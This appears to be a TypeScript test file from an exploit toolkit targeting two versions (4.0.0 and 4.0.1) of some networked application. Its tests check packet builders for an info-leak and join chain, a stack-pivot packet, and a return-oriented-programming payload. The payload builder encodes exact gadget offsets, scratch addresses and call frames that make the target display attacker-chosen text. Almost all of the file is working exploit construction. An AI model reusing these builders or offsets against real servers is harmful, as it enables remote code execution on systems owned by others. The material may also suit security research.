import * as assert from "node:assert/strict";
import { test } from "node:test";
import { protoHeader, type WValues } from "../../../src/core/wire.ts";
import {
  buildChainACreationPayload,
  buildChainAMeshJoinPayload,
  buildChainAPrefill,
  buildChainAType7Payload,
  buildK1Payload,
  buildN1Packet as buildN1PacketV400
} from "../../../src/versions/v400/packets.ts";
import {
  buildL3RopPayload as buildL3RopPayloadV400,
  maxRopFrames,
  maxTextLengthForBothFields
} from "../../../src/versions/v400/rop.ts";
import {
  buildChainACreationPayload as buildV401Creation,
  buildChainAPrefill as buildV401Prefill,
  buildChainAType7Payload as buildV401Type7,
  buildK1Payload as buildK1PayloadV401,
  buildN1Packet as buildN1PacketV401
} from "../../../src/versions/v401/packets.ts";
import { buildL3RopPayload as buildL3RopPayloadV401 } from "../../../src/versions/v401/rop.ts";
import { V400_PROFILE, V401_PROFILE } from "../../../src/versions/index.ts";

const MAIN_BASE = 0x8504000n;
const W: WValues = { w20: 0xc0a8016c0000c000n, w28: 0x18083206, w2c: 0x016cc000 };

test("v4.0.0 Chain A and K-1 packet builders match v4.0.1", () => {
  assert.deepEqual(buildChainAPrefill("127.0.0.1", 45123), buildV401Prefill("127.0.0.1", 45123));
  assert.deepEqual(buildChainACreationPayload(W, "127.0.0.1", 45123), buildV401Creation(W, "127.0.0.1", 45123));
  assert.deepEqual(buildChainAType7Payload(W), buildV401Type7(W));
  assert.deepEqual(
    buildChainAMeshJoinPayload(),
    Buffer.concat([protoHeader(8, 0x1800), Buffer.from([1, 0xfd, 0, 0, 0, 0, 0, 0])])
  );
  assert.deepEqual(buildK1Payload(W, "127.0.0.1"), buildK1PayloadV401(W, "127.0.0.1"));

  const body = Buffer.alloc(0xa4);
  body.writeBigUInt64LE(MAIN_BASE + 0x12d9580n, 0x93);
  const parsed = Buffer.concat([protoHeader(body.length, 0x1800), body]);
  // parseJoinResponseLeak is a generic body[0x93:0x9b] read in v4.0.0 too.
  assert.equal(parsed.readBigUInt64LE(0x18 + 0x93), MAIN_BASE + 0x12d9580n);
});

test("v4.0.0 N-1 packet differs from v4.0.1 only at V and pivot grid words", () => {
  const v400 = buildN1PacketV400(MAIN_BASE, V400_PROFILE);
  const v401 = buildN1PacketV401(MAIN_BASE, V401_PROFILE);
  assert.equal(v400.length, 0x517);
  assert.equal(v400[0], 1);
  assert.equal(v400.readUInt32BE(1), 0x512);
  const body = v400.subarray(5);
  assert.equal(body.readBigUInt64LE(0x5e), MAIN_BASE + 0x12de2a0n);
  assert.equal(body.readBigUInt64LE(0x8e), MAIN_BASE + 0x1debc9cn);
  assert.equal(body.readBigUInt64LE(0x96), 0n);
  assert.equal(body[0xa6], 0);

  const diffs: number[] = [];
  for (let i = 0; i < v400.length; i += 1) {
    if (v400[i] !== v401[i]) diffs.push(i);
  }
  // Only bytes of the two qwords at packet offsets 5+0x5e and 5+0x8e.
  for (const offset of diffs) {
    const inV = offset >= 5 + 0x5e && offset < 5 + 0x66;
    const inPivot = offset >= 5 + 0x8e && offset < 5 + 0x96;
    assert.ok(inV || inPivot, `unexpected N-1 diff at 0x${offset.toString(16)}`);
  }
});

test("v4.0.0 L-3 ROP payload uses shifted gadgets and scratch", () => {
  const rop = buildL3RopPayloadV400("Hello World!", MAIN_BASE, V400_PROFILE);
  assert.equal(rop.body.length, 0x3fc);
  assert.equal(rop.payload.length, 0x30 + 0x3fc);
  assert.equal(rop.storeCount, 6);
  assert.equal(rop.framesUsed, 7);
  assert.equal(rop.maxFrames, maxRopFrames());
  assert.equal(rop.maxFrames, 11);

  const body = rop.body;
  const abs = (offset: number): bigint => MAIN_BASE + BigInt(offset);
  assert.equal(body.readBigUInt64LE(0x24), abs(0x1c40));
  assert.equal(body.readBigUInt64LE(0x34), abs(0x10cc));
  assert.equal(body.readBigUInt64LE(0x4c), abs(0x75be8));
  assert.equal(body.readBigUInt64LE(0x64), abs(0x12a1000));
  assert.equal(body.readBigUInt64LE(0x74), abs(0x6d7020));
  assert.equal(body.readBigUInt64LE(0x24), abs(V400_PROFILE.offsets.popG1));
  assert.equal(body.readBigUInt64LE(0x34), abs(V400_PROFILE.offsets.popG2));
  assert.equal(body.readBigUInt64LE(0x4c), abs(V400_PROFILE.offsets.storeX1));
  assert.equal(body.readBigUInt64LE(0x64), abs(V400_PROFILE.offsets.scratch));
  assert.equal(body.readBigUInt64LE(0x74), abs(V400_PROFILE.offsets.callG3));

  // First and final call frames use v4.0.0 ShowApplicationError/park targets.
  const first = 0x7c;
  assert.equal(body.readBigUInt64LE(first + 0x18), 0x0000000000000102n);
  assert.equal(body.readBigUInt64LE(first + 0x20), abs(0x75be8));
  assert.equal(body.readBigUInt64LE(first + 0x38), abs(0x12a1000 + 0x08));
  assert.equal(body.readBigUInt64LE(first + 0x48), abs(0x6d7020));
  const last = 0x7c + 5 * 0x50;
  assert.equal(body.readBigUInt64LE(last + 0x20), abs(0x1b69770));
  assert.equal(body.readBigUInt64LE(last + 0x38), abs(0x12a1000));
  assert.equal(body.readBigUInt64LE(last + 0x48), abs(0x6d7020));
  const finalBase = 0x7c + 6 * 0x50;
  assert.equal(finalBase, 0x25c);
  assert.equal(body.readBigUInt64LE(finalBase + 0x48), abs(0x6abd10));

  assert.equal(maxTextLengthForBothFields(), 28);
  assert.doesNotThrow(() => buildL3RopPayloadV400("A".repeat(28), MAIN_BASE));
  assert.throws(() => buildL3RopPayloadV400("A".repeat(29), MAIN_BASE), /fits at most|Maximum ASCII/);
});

test("v4.0.0 L-3 payload byte differences vs v4.0.1 are confined to gadget/scratch slots", () => {
  const v400 = buildL3RopPayloadV400("Hello World!", MAIN_BASE, V400_PROFILE).body;
  const v401 = buildL3RopPayloadV401("Hello World!", MAIN_BASE, V401_PROFILE).body;
  assert.equal(v400.length, v401.length);
  // Frame layout offsets remain identical.
  assert.equal(v400.readUInt32BE(4), 0x1000);
  assert.equal(v400[8], 2);
  assert.equal(v400[10], 1);
  assert.equal(v400[11], 249);
  assert.notDeepEqual(v400, v401);
});
